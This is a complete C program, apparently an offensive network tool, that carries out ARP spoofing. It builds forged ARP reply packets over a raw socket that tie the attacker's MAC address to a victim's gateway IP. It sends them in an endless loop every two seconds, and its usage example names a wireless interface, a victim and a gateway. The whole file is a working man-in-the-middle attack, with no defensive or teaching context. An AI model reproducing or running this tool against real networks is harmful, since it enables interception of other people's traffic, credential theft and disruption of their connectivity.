#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/socket.h>
#include <sys/ioctl.h>
#include <netinet/if_ether.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <net/if.h>
#include <linux/if_packet.h>

// full packet = Ethernet header + ARP header
#define PKT_LEN 42

// get MAC address of our interface
void get_mac(int sock, const char *iface, 
             uint8_t *mac) {
    struct ifreq ifr;
    strncpy(ifr.ifr_name, iface, IFNAMSIZ-1);
    ioctl(sock, SIOCGIFHWADDR, &ifr);
    memcpy(mac, ifr.ifr_hwaddr.sa_data, 6);
}

// get interface index
int get_iface_index(int sock, 
                    const char *iface) {
    struct ifreq ifr;
    strncpy(ifr.ifr_name, iface, IFNAMSIZ-1);
    ioctl(sock, SIOCGIFINDEX, &ifr);
    return ifr.ifr_ifindex;
}

void send_arp_spoof(const char *iface,
                    const char *target_ip,
                    const char *spoof_ip) {

    // raw socket — Layer 2 access 👑
    int sock = socket(AF_PACKET, 
                      SOCK_RAW, 
                      htons(ETH_P_ARP));
    if (sock < 0) {
        perror("socket");
        return;
    }

    uint8_t attacker_mac[6];
    get_mac(sock, iface, attacker_mac);
    int iface_idx = get_iface_index(sock, iface);

    // build packet buffer
    uint8_t packet[PKT_LEN];
    memset(packet, 0, PKT_LEN);

    // ── ETHERNET HEADER (14 bytes) ──
    struct ethhdr *eth = (struct ethhdr *)packet;
    
    // destination: broadcast ff:ff:ff:ff:ff:ff
    memset(eth->h_dest, 0xff, 6);
    
    // source: our MAC
    memcpy(eth->h_source, attacker_mac, 6);
    
    // ethertype: ARP
    eth->h_proto = htons(ETH_P_ARP);

    // ── ARP HEADER (28 bytes) ──
    struct ether_arp *arp = 
        (struct ether_arp *)(packet + 14);

    arp->arp_hrd = htons(ARPHRD_ETHER); // Ethernet
    arp->arp_pro = htons(ETH_P_IP);     // IPv4
    arp->arp_hln = 6;                   // MAC size
    arp->arp_pln = 4;                   // IP size
    arp->arp_op  = htons(ARPOP_REPLY);  // Reply 😈

    // sender MAC = attacker MAC
    memcpy(arp->arp_sha, attacker_mac, 6);

    // sender IP = spoofed IP (victim thinks
    //             this is the gateway)
    inet_pton(AF_INET, spoof_ip,
              arp->arp_spa);

    // target MAC = broadcast
    memset(arp->arp_tha, 0xff, 6);

    // target IP = victim IP
    inet_pton(AF_INET, target_ip,
              arp->arp_tpa);

    // ── SEND ──
    struct sockaddr_ll addr;
    memset(&addr, 0, sizeof(addr));
    addr.sll_ifindex = iface_idx;
    addr.sll_halen   = ETH_ALEN;
    memset(addr.sll_addr, 0xff, 6);

    // send continuously
    printf("🔴 ARP Spoofing started\n");
    printf("   Target : %s\n", target_ip);
    printf("   Spoofing: %s\n", spoof_ip);
    printf("   As MAC  : ");
    for(int i = 0; i < 6; i++)
        printf("%02x%s", attacker_mac[i],
               i < 5 ? ":" : "\n");

    while(1) {
        sendto(sock, packet, PKT_LEN, 0,
               (struct sockaddr *)&addr,
               sizeof(addr));
        printf("   [+] ARP reply sent\n");
        sleep(2); // send every 2 seconds
    }

    close(sock);
}

int main(int argc, char *argv[]) {
    if (argc != 4) {
        printf("Usage: %s <iface> "
               "<target_ip> <spoof_ip>\n",
               argv[0]);
        printf("Example: %s wlan0 "
               "192.168.1.50 192.168.1.1\n",
               argv[0]);
        return 1;
    }

    send_arp_spoof(argv[1], 
                   argv[2], 
                   argv[3]);
    return 0;
}
